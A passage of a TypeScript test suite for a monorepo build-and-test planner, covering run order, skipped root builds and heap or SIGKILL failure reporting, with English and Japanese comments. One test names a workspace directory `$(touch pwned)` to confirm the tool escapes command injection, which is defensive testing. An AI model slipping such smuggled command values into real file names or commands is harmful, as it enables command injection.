    // why the suite sits in notRun.
    //
    // 日本語
    // ワークスペース経路では、全スイートが削られたときに予算を名指しする。単一ルートのリポジトリは
    // testScope を持たず、その注記は以前「パッケージがテストスクリプトを定義していない」と主張していた —
    // そのスクリプトこそがスイートが notRun に入っている理由なのに。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        scripts: { build: 'exit 0', test: 'exit 0' },
      }),
    );
    writePlan(['src/a.ts']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      budget: 16,
      install: false,
      exec: (command) => {
        calls.push(command);
        if (command.startsWith('npm run build')) {
          // Real wall clock, so the budget actually drains.
          // 実時間を消費させるので、予算が実際に減る。
          Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 2000);
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(calls).toEqual(['npm run build']);
    expect(rep.test).toEqual([]);
    expect(rep.note).toContain(
      'whole-call budget was spent before any suite could run',
    );
    expect(rep.note).not.toContain('defines no test script');
    expect(rep.note).toContain('not run: .');
    expect(rep.ok).toBe(true);
    // The structural stamp: build green, no probe, no scope — without it the
    // resume split read this exact report as COMPLETED with no suite to run,
    // certified the one existing suite as finished, and dropped the fresh
    // re-run advice that is the only path to ever running it.
    //
    // 日本語
    // 構造上のスタンプ: ビルドは緑、プローブではない、スコープ無し — これが無いと、再開時の分岐はまさにこの
    // レポートを「実行すべきスイートが無いまま完了した」と読み、唯一存在するスイートを完了済みと認定し、
    // それを実行する唯一の道である新規再実行の案内を落としていた。
    expect(rep.endedBeforeTests).toBe(true);
  });

  it('runs the AFFECTED workspace first, so the budget trims dependents, never the changed suite', () => {
    // The closure is alphabetical — `alpha` before `zebra` — but the diff
    // changed zebra, and its own suite is the one most likely to catch the
    // regression. The run order must put it first.
    //
    // 日本語
    // クロージャはアルファベット順 — `alpha` が `zebra` より先 — だが、差分が変更したのは zebra で、
    // 回帰を捕まえる可能性が最も高いのはそれ自身のスイートだ。実行順はそれを先頭にしなければならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/zebra', {
      name: '@x/zebra',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/alpha', {
      name: '@x/alpha',
      dependencies: { '@x/zebra': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/zebra/src/a.ts']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/zebra"',
      'npm test --workspace="packages/alpha"',
    ]);
    expect(rep.ok).toBe(true);
  });

  it('skips a fan-out root BUILD — the scoped loop already builds the members it drives', () => {
    // The root devDepends on the changed member and its build is
    // `npm run build --workspaces`: running it as one bare command is the
    // whole-monorepo build this command exists to refuse.
    //
    // 日本語
    // ルートは変更メンバーに devDepends し、そのビルドは `npm run build --workspaces`: それを素の 1 コマンドとして
    // 実行することは、このコマンドが拒否するために存在する、モノレポ全体のビルドそのものだ。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: {
          build: 'npm run build --workspaces --if-present',
          test: 'exit 0',
        },
        devDependencies: { '@x/core': '*' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    // The root is in the graph (its edges matter) but its aggregator build
    // must not execute — and must not linger in the reported build set, or
    // the report names a build that never ran.
    //
    // 日本語
    // ルートはグラフ内にある（その辺 edge が意味を持つ）が、その集約ビルドは実行してはならない — そして
    // 報告されるビルド集合に残ってもならない。さもないとレポートが実行されなかったビルドを名指しすることになる。
    expect(rep.buildSet).not.toContain('.');
    expect(calls).not.toContain('npm run build');
    expect(rep.note).not.toContain('plus the root package');
    // The root's NON-fan-out test still runs as a dependent.
    // ルートの「展開しない」テストは依存元として引き続き実行される。
    expect(calls).toContain('npm test');
    expect(rep.ok).toBe(true);
  });

  // This repo's shape since the pnpm migration: the root depends on its
  // members, and its build is `node scripts/build.js`, which runs every
  // workspace's build — and may do work of its own, like the
  // `root-artifact.json` a root suite of its own would read.
  //
  // 日本語
  // pnpm 移行後のこのリポジトリの形: ルートはメンバーに依存し、そのビルドは `node scripts/build.js` で、
  // それが全ワークスペースのビルドを実行する — そして独自の作業もし得る。たとえばルート自身のスイートが
  // 読むであろう `root-artifact.json` の生成など。
  // 【補足】handOffRoot はその形のルートを作るヘルパー、runRecordingKinds は exec に渡された
  // （コマンド, 種別 kind）の組を記録しながら runBuildTest を実行するヘルパー。
  const handOffRoot = (scripts: { test: string }): void => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: {
          build:
            'cross-env NODE_OPTIONS="--max-old-space-size=6144" node scripts/build.js',
          ...scripts,
        },
        devDependencies: { '@x/core': '*' },
      }),
    );
    mkdirSync(join(root, 'scripts'));
    writeFileSync(
      join(root, 'scripts', 'build.js'),
      "execSync('corepack pnpm -r run build', { stdio: 'inherit' });\n" +
        "writeFileSync('root-artifact.json', '{}');\n",
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    for (const island of ['i1', 'i2', 'i3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/core/src/a.ts']);
  };
  const runRecordingKinds = (): {
    rep: BuildTestReport;
    calls: Array<[string, string | undefined]>;
  } => {
    const calls: Array<[string, string | undefined]> = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command, _cwd, _timeoutMs, kind) => {
        calls.push([command, kind]);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    return { rep, calls };
  };

  it('skips a root BUILD that hands off to a script fanning out with `pnpm -r`, and says so', () => {
    // This repo's root `test` fans out too, so no root suite reads what the
    // root build makes. Running it after the scoped loop rebuilt the whole
    // monorepo and spent the rest of the budget before any suite started.
    //
    // 日本語
    // このリポジトリのルートの `test` も展開するので、ルートのビルドが作るものを読むルートのスイートは無い。
    // 以前はそれを範囲付きループの後に実行したため、モノレポ全体を再ビルドし、スイートが始まる前に
    // 残りの予算を使い切っていた。
    handOffRoot({
      test: 'cross-env NODE_OPTIONS="--max-old-space-size=3072" npm run test --workspaces --if-present',
    });
    const { rep, calls } = runRecordingKinds();
    expect(rep.buildSet).toEqual(['packages/core']);
    expect(calls.map(([c]) => c)).not.toContain('npm run build');
    // Builds are marked as builds — that is what hands them the heap.
    // ビルドはビルドとしてマークされる — それがビルドにヒープを渡す根拠になる。
    expect(calls).toContainEqual([
      'npm run build --workspace="packages/core"',
      'build',
    ]);
    // What else the script does did not run, and the report says so —
    // claiming no more coverage than `buildSet` shows.
    //
    // 日本語
    // スクリプトが行うその他の作業は実行されず、レポートはそう述べる —
    // `buildSet` が示す以上のカバレッジを主張しない。
    expect(rep.note).toContain(
      'The root `build` did not run: it runs `scripts/build.js`',
    );
    expect(rep.note).toContain('built only the ones in `buildSet`');
    expect(rep.note).not.toContain('built above');
    expect(rep.skippedRootBuild).toBe('scripts/build.js');
    expect(rep.ok).toBe(true);
  });

  it('runs a hand-off root BUILD as written when the root has a suite of its own', () => {
    // The script also writes the file the root suite reads. Skipping it
    // would fail that suite with ENOENT — a failure the diff did not cause.
    //
    // 日本語
    // スクリプトはルートのスイートが読むファイルも書く。それをスキップすると、そのスイートは ENOENT で失敗する —
    // 差分が原因ではない失敗だ。
    handOffRoot({ test: 'node -e "require(\'./root-artifact.json\')"' });
    const { rep, calls } = runRecordingKinds();
    const commands = calls.map(([c]) => c);
    expect(calls).toContainEqual(['npm run build', 'build']);
    expect(commands.indexOf('npm run build')).toBeLessThan(
      commands.indexOf('npm test'),
    );
    expect(rep.buildSet).toContain('.');
    expect(rep.note).toContain('plus the root package');
    expect(rep.note).not.toContain('did not run');
  });

  // 【補足】メンバーがルートに依存している場合も、引き渡し型のルートビルドはそのまま、メンバーより先に実行されること。
  it('runs a hand-off root BUILD as written when a member depends on the root', () => {
    handOffRoot({ test: 'npm run test --workspaces --if-present' });
    pkg('packages/app', {
      name: '@x/app',
      scripts: { build: 'exit 0', test: 'exit 0' },
      dependencies: { r: '*' },
    });
    const { rep, calls } = runRecordingKinds();
    const commands = calls.map(([c]) => c);
    expect(commands).toContain('npm run build');
    expect(commands.indexOf('npm run build')).toBeLessThan(
      commands.indexOf('npm run build --workspace="packages/app"'),
    );
    expect(rep.buildSet).toContain('.');
  });

  it('says the hand-off root build did not run on a build failure too', () => {
    // A failed build is the report an agent reads hardest, and the one that
    // returns before the end of the run.
    //
    // 日本語
    // 失敗したビルドは、エージェントが最も熱心に読むレポートであり、実行の最後より前に return するレポートでもある。
    handOffRoot({ test: 'npm run test --workspaces --if-present' });
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => ({
        command,
        exitCode: command.startsWith('npm run build') ? 2 : 0,
        seconds: 1,
        timedOut: false,
        output: "src/a.ts(1,1): error TS2304: Cannot find name 'x'.",
      }),
    });
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('Correlate the errors below');
    expect(rep.note).toContain(
      'The root `build` did not run: it runs `scripts/build.js`',
    );
    expect(rep.skippedRootBuild).toBe('scripts/build.js');
  });

  it('runs a single-root hand-off build, and does not say it did not', () => {
    // No `workspaces` field — members declared in pnpm-workspace.yaml only —
    // so the root is the one package there is, and its build is the build.
    //
    // 日本語
    // `workspaces` フィールドが無い — メンバーは pnpm-workspace.yaml でのみ宣言 — ので、ルートが唯一の
    // パッケージであり、そのビルドがビルドそのものである。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        scripts: { build: 'node scripts/build.js' },
      }),
    );
    mkdirSync(join(root, 'scripts'));
    writeFileSync(
      join(root, 'scripts', 'build.js'),
      "execSync('corepack pnpm -r run build');\n",
    );
    writePlan(['src/a.ts']);
    const { rep, calls } = runRecordingKinds();
    expect(calls).toContainEqual(['npm run build', 'build']);
    expect(rep.note).not.toContain('did not run');
    expect(rep.skippedRootBuild).toBeUndefined();
  });

  // 【補足】展開（`pnpm -r`）に独自のコマンドが && で連結されたルートビルドは、スキップした上で
  // 「何が実行されなかったか」を注記に書くこと。
  it('says what a fan-out root build chained with commands of its own left undone', () => {
    const build = 'corepack pnpm -r run build && node scripts/copy-assets.js';
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { build, test: 'pnpm -r run test' },
        devDependencies: { '@x/core': '*' },
      }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);
    const { rep, calls } = runRecordingKinds();
    expect(calls.map(([c]) => c)).not.toContain('npm run build');
    expect(rep.note).toContain(
      `The root \`build\` did not run: it runs \`${build}\``,
    );
    // A bare fan-out does nothing of its own, and says nothing.
    // 素の展開は独自の作業をしないので、何も言わない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { build: 'pnpm -r run build', test: 'pnpm -r run test' },
        devDependencies: { '@x/core': '*' },
      }),
    );
    expect(runRecordingKinds().rep.note).not.toContain('did not run:');
  });

  it('names every command a chained root build would have run, whatever joins them', () => {
    // A sibling command named nowhere leaves a failure over what it writes
    // unexplained — and the agent files that against the PR.
    //
    // 日本語
    // どこにも名指しされない兄弟コマンドがあると、それが書くものに関する失敗が説明されないまま残り —
    // エージェントはそれを PR のせいにしてしまう。
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);
    mkdirSync(join(root, 'scripts'));
    writeFileSync(
      join(root, 'scripts', 'build.js'),
      "execSync('corepack pnpm -r run build');\n",
    );
    for (const build of [
      'pnpm -r run build | tee build.log',
      'pnpm -r run build\nnode scripts/gen.js',
      // A hand-off chained with a command of its own.
      // 引き渡しに独自のコマンドを連結したもの。
      'node scripts/build.js && node scripts/gen.js',
    ]) {
      writeFileSync(
        join(root, 'package.json'),
        JSON.stringify({
          name: 'r',
          workspaces: ['packages/*'],
          scripts: { build, test: 'pnpm -r run test' },
          devDependencies: { '@x/core': '*' },
        }),
      );
      const { rep, calls } = runRecordingKinds();
      expect(calls.map(([c]) => c)).not.toContain('npm run build');
      expect(rep.skippedRootBuild).toBe(build);
      expect(rep.note).toContain(
        `The root \`build\` did not run: it runs \`${build}\``,
      );
    }
  });

  // 【補足】ここからヒープ枯渇（JavaScript heap out of memory）や外部からの kill（SIGKILL / exit 137）を
  // 「インフラ要因」として分類するテスト群。差分の欠陥（Critical）と誤認させないことが目的。
  it('reports a build that ran out of JavaScript heap as infrastructure, not a compile error', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => ({
        command,
        exitCode: command.startsWith('npm run build') ? 134 : 0,
        seconds: 1,
        timedOut: false,
        output: command.startsWith('npm run build')
          ? 'FATAL ERROR: Ineffective mark-compacts near heap limit Allocation failed - JavaScript heap out of memory\nError: Command failed: tsc --build'
          : '',
      }),
    });
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('ran out of JavaScript heap');
    expect(rep.note).not.toContain('Correlate');
    // The diff changes the package that died: what it added may be what
    // outgrew the heap, so the note does not excuse it outright.
    //
    // 日本語
    // 差分が変更したのは死んだパッケージそのもの: 追加したものがヒープを超えさせた原因かもしれないので、
    // 注記はそれを無条件には免責しない。
    expect(rep.note).toContain("within the diff's reach");
    expect(rep.note).not.toContain('not a defect in the diff');
  });

  it('does not excuse a memory death in a package that depends on the one the diff changes', () => {
    // A type too big to compile surfaces where it is instantiated — the
    // consumer's compile, which is why the build set holds the consumers.
    //
    // 日本語
    // 大きすぎてコンパイルできない型は、それがインスタンス化される場所で表面化する — つまり利用者のコンパイルで。
    // だからビルド集合には利用者が含まれている。
    // 【補足】ヒープ枯渇（exit 134 + V8 のバナー）と外部 kill（exit 137）の両方について、差分の到達範囲内では
    // 「差分の欠陥ではない」と免責しないことを確かめる。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/app', {
      name: '@x/app',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);
    for (const death of [
      {
        exitCode: 134,
        output:
          'FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory',
      },
      { exitCode: 137, output: 'Killed' },
    ]) {
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        timeout: 60,
        install: false,
        exec: (command) => ({
          command,
          seconds: 1,
          timedOut: false,
          ...(command.includes('packages/app')
            ? death
            : { exitCode: 0, output: '' }),
        }),
      });
      expect(rep.ok).toBe(false);
      expect(rep.note).toContain('packages/app');
      expect(rep.note).toContain("within the diff's reach");
      expect(rep.note).not.toContain('not a defect in the diff');
    }
  });

  it('does not excuse a memory death in the root build when the diff changes a root-level file', () => {
    // A member depends on the root, so the root builds — but as a dependency,
    // not as a dependent, and only a root-level change reaches it.
    //
    // 日本語
    // メンバーがルートに依存しているのでルートはビルドされる — ただし依存元ではなく依存先として。
    // そしてルートに届くのはルート直下の変更だけである。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { build: 'tsc -b' },
      }),
    );
    pkg('packages/app', {
      name: '@x/app',
      dependencies: { r: '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    const note = (changed: string[]): string => {
      writePlan(changed);
      return runBuildTest({
        plan: planPath,
        worktree: root,
        timeout: 60,
        install: false,
        exec: (command) => ({
          command,
          seconds: 1,
          timedOut: false,
          exitCode: command === 'npm run build' ? 134 : 0,
          output:
            command === 'npm run build'
              ? 'FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory'
              : '',
        }),
      }).note;
    };
    const rootChanged = note(['packages/app/src/a.ts', 'tsconfig.base.json']);
    expect(rootChanged).toContain('`npm run build` ran out of JavaScript heap');
    expect(rootChanged).toContain("within the diff's reach");
    expect(rootChanged).not.toContain('not a defect in the diff');
    expect(note(['packages/app/src/a.ts'])).toContain(
      'not a defect in the diff',
    );
  });

  // 【補足】死んだパッケージ（core）が差分の変更対象でも、その依存元でもない（app が core に依存する側）なら、
  // ヒープ枯渇はインフラ要因として「差分の欠陥ではない」と書くこと。
  it('calls a heap death infrastructure when the package that died is one the diff does not change', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/app', {
      name: '@x/app',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/app/src/a.ts']);
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => ({
        command,
        exitCode: command.includes('packages/core') ? 1 : 0,
        seconds: 1,
        timedOut: false,
        // The banner itself was cut from the trimmed output; `run()` measured
        // it off the raw text.
        //
        // 日本語
        // バナー自体は切り詰め後の出力から切り落とされていた。`run()` が生テキストからそれを測定した（heapExhausted）。
        output: 'npm error command failed',
        ...(command.includes('packages/core') ? { heapExhausted: true } : {}),
      }),
    });
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('ran out of JavaScript heap');
    expect(rep.note).toContain('not a defect in the diff');
    expect(rep.note).not.toContain('Correlate');
  });

  it('reports a build killed from outside (exit 137, no banner) as infrastructure, and does not retry it', () => {
    // npm passes the script's 137 through; the OOM killer prints nothing of
    // its own. What the build printed before it died can still name a
    // module, and a retry would only die the same way.
    //
    // 日本語
    // npm はスクリプトの 137 をそのまま返す。OOM キラーは自分では何も出力しない。死ぬ前にビルドが出力したものが
    // モジュールを名指ししていることはあり得るが、再試行しても同じように死ぬだけだ。
    // 【補足】137 = 128 + 9（SIGKILL）。ここでは TS2307 を含む出力でも widening による再試行をしないことを確認する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/app', {
      name: '@x/app',
      dependencies: { '@x/core': '*' },
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/i1', { name: '@x/i1', scripts: { build: 'exit 0' } });
    writePlan(['packages/app/src/a.ts']);
    const builds: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        if (command.startsWith('npm run build')) builds.push(command);
        const core = command === 'npm run build --workspace="packages/core"';
        return {
          command,
          exitCode: core ? 137 : 0,
          seconds: 1,
          timedOut: false,
          output: core
            ? "src/a.ts(1,1): error TS2307: Cannot find module '@x/i1' or its corresponding type declarations.\nKilled"
            : '',
        };
      },
    });
    expect(builds).toEqual(['npm run build --workspace="packages/core"']);
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('was killed (SIGKILL)');
    // `packages/core` is what `packages/app` compiles against, untouched.
    // `packages/core` は `packages/app` がコンパイル時に依存する先で、差分では触れられていない。
    expect(rep.note).toContain('not a defect in the diff');
    expect(rep.note).not.toContain('Correlate');
  });

  it('does not take every death with no exit status for an outside kill', () => {
    // A command that could not start, a crash, and the boxed spawn's own
    // SIGKILL when the output overran its buffer all leave no status too.
    //
    // 日本語
    // 起動できなかったコマンド、クラッシュ、出力がバッファを超えたときの箱入り spawn 自身による SIGKILL も、
    // いずれも終了ステータスを残さない。
    // 【補足】signal が SIGKILL で、かつ spawnError が無いときだけ「外部から kill された」と分類すること。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);
    const noteFor = (death: Partial<CommandResult>): string =>
      runBuildTest({
        plan: planPath,
        worktree: root,
        timeout: 60,
        install: false,
        exec: (command) => ({
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
          ...(command.startsWith('npm run build')
            ? { exitCode: null, ...death }
            : {}),
        }),
      }).note;
    for (const death of [
      {},
      { spawnError: 'ENOENT' },
      { signal: 'SIGSEGV' },
      { signal: 'SIGKILL', spawnError: 'ENOBUFS' },
    ]) {
      const note = noteFor(death);
      expect(note).not.toContain('was killed (SIGKILL)');
      expect(note).toContain('Correlate');
    }
    expect(noteFor({ signal: 'SIGKILL' })).toContain('was killed (SIGKILL)');
  });

  // 【補足】ヒープ枯渇したビルドの出力に TS2307 が含まれていても、widening して再試行しないこと。
  it('does not widen and retry a build that ran out of heap, whatever module its output names', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/i1', { name: '@x/i1', scripts: { build: 'exit 0' } });
    writePlan(['packages/core/src/a.ts']);
    const builds: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        if (command.startsWith('npm run build')) builds.push(command);
        const core = command === 'npm run build --workspace="packages/core"';
        return {
          command,
          exitCode: core ? 134 : 0,
          seconds: 1,
          timedOut: false,
          output: core
            ? "src/a.ts(1,1): error TS2307: Cannot find module '@x/i1' or its corresponding type declarations.\n" +
              'FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory'
            : '',
        };
      },
    });
    expect(builds).toEqual(['npm run build --workspace="packages/core"']);
    expect(rep.note).toContain('ran out of JavaScript heap');
  });

  // 【補足】テスト（スイート）がヒープ枯渇で死んだ場合も「Correlate（差分と突き合わせよ）」ではなく
  // ヒープの文言になり、タイムアウト扱いにもならないこと。
  it('gives a suite that ran out of heap the heap sentence, not the correlate one', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        const test = command.startsWith('npm test');
        return {
          command,
          exitCode: test ? 134 : 0,
          seconds: 1,
          timedOut: false,
          output: test
            ? 'FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory'
            : '',
        };
      },
    });
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('1 command(s) ran out of JavaScript heap');
    expect(rep.note).toContain("within the diff's reach");
    expect(rep.note).not.toContain('Correlate');
    expect(rep.note).not.toContain('ran out of time');
  });

  it('tells a suite that died of heap from one whose failure only quotes the banner', () => {
    // Measured on vitest 3: a worker that dies of heap ends the run with
    // status 1 and V8's banner at a line start. An assertion that fails over
    // the same text echoes it behind a diff marker, a quote or a code frame.
    //
    // 日本語
    // vitest 3 で実測: ヒープで死んだワーカーは実行を終了ステータス 1 で終わらせ、V8 のバナーは行頭に出る。
    // 同じテキストについて失敗したアサーションは、それを diff の記号、引用符、コードフレームの後ろに反響させる。
    // 【補足】行頭のバナーだけをヒープ枯渇とみなし、アサーション出力内の引用は通常のテスト失敗として扱うこと。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);
    const banner =
      'FATAL ERROR: Reached heap limit Allocation failed - JavaScript heap out of memory';
    const noteFor = (output: string): string =>
      runBuildTest({
        plan: planPath,
        worktree: root,
        timeout: 60,
        install: false,
        exec: (command) => {
          const test = command.startsWith('npm test');
          return {
            command,
            exitCode: test ? 1 : 0,
            seconds: 1,
            timedOut: false,
            output: test ? output : '',
          };
        },
      }).note;
    for (const echoed of [
      `- Expected\n+ Received\n\n+ ${banner}`,
      `AssertionError: expected 'a\\n${banner}' to contain 'b'`,
      `    290|       '${banner}';`,
    ]) {
      const note = noteFor(` FAIL  src/a.test.ts > case\n${echoed}`);
      expect(note).toContain('Correlate');
      expect(note).not.toContain('ran out of JavaScript heap');
    }
    const worker = noteFor(
      `<--- JS stacktrace --->\n\n${banner}\n----- Native stack trace -----\n` +
        'Error: Channel closed',
    );
    expect(worker).toContain('ran out of JavaScript heap');
    expect(worker).not.toContain('Correlate');
  });

  // 【補足】スイートが外部から kill（137）された場合は SIGKILL の文言になり、Correlate にはならないこと。
  it('gives a suite killed from outside the SIGKILL sentence, not the correlate one', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        const test = command.startsWith('npm test');
        return {
          command,
          exitCode: test ? 137 : 0,
          seconds: 1,
          timedOut: false,
          output: test ? 'Killed' : '',
        };
      },
    });
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('1 command(s) were killed (SIGKILL)');
    expect(rep.note).toContain("within the diff's reach");
    expect(rep.note).not.toContain('Correlate');
  });

  // 【補足】テスト失敗時の注記にもスコープ外ファイル（scripts/build.js）の注意書きが載ること。
  it('carries the caveat on a FAILURE note too — the note is what the brief renders first', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 1' },
    });
    for (const island of ['i1', 'i2', 'i3']) {
      pkg(`packages/${island}`, {
        name: `@x/${island}`,
        scripts: { test: 'exit 0' },
      });
    }
    writePlan(['packages/a/src/x.ts', 'scripts/build.js']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => ({
        command,
        exitCode: command.startsWith('npm test') ? 1 : 0,
        seconds: 1,
        timedOut: false,
        output: '1 failing',
      }),
    });
    expect(rep.ok).toBe(false);
    expect(rep.note).toContain('failed');
    expect(rep.note).toContain('Caveat:');
    expect(rep.note).toContain('scripts/build.js');
  });

  it('shell-escapes a workspace dir name — the tree is PR-authored input', () => {
    // A dir named `$(touch pwned)` would execute inside double quotes on a
    // POSIX shell: `$()` and backticks stay live there. The command line must
    // escape it.
    //
    // 日本語
    // `$(touch pwned)` という名前のディレクトリは、POSIX シェルではダブルクォート内でも実行されてしまう:
    // `$()` とバッククォートはそこでも有効なままだ。コマンドラインはそれをエスケープしなければならない。
    // 【補足】ワークスペースのディレクトリ名は PR の作者が自由に決められる入力なので、コマンドインジェクション
    // 対策として `$` などをバックスラッシュでエスケープしていることを固定するセキュリティ上のテスト。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/$(touch pwned)', {
      name: '@x/evil',
      scripts: { test: 'exit 0' },
    });
    pkg('packages/island', { name: '@x/island', scripts: { test: 'exit 0' } });
    writePlan(['packages/$(touch pwned)/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/\\$(touch pwned)"',
    ]);
  });

  // 【補足】ワークスペース外のスクリプトだけを変えた差分では何も実行せず、注意書きを出し、「完全な答え」とは言わないこと。
  it('certifies nothing to run for an outside-only diff, and names the caveat — never a complete answer', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { test: 'exit 0' } });
    writePlan(['scripts/build.js']);

    const rep = runBuildTest({
      plan: planPath,
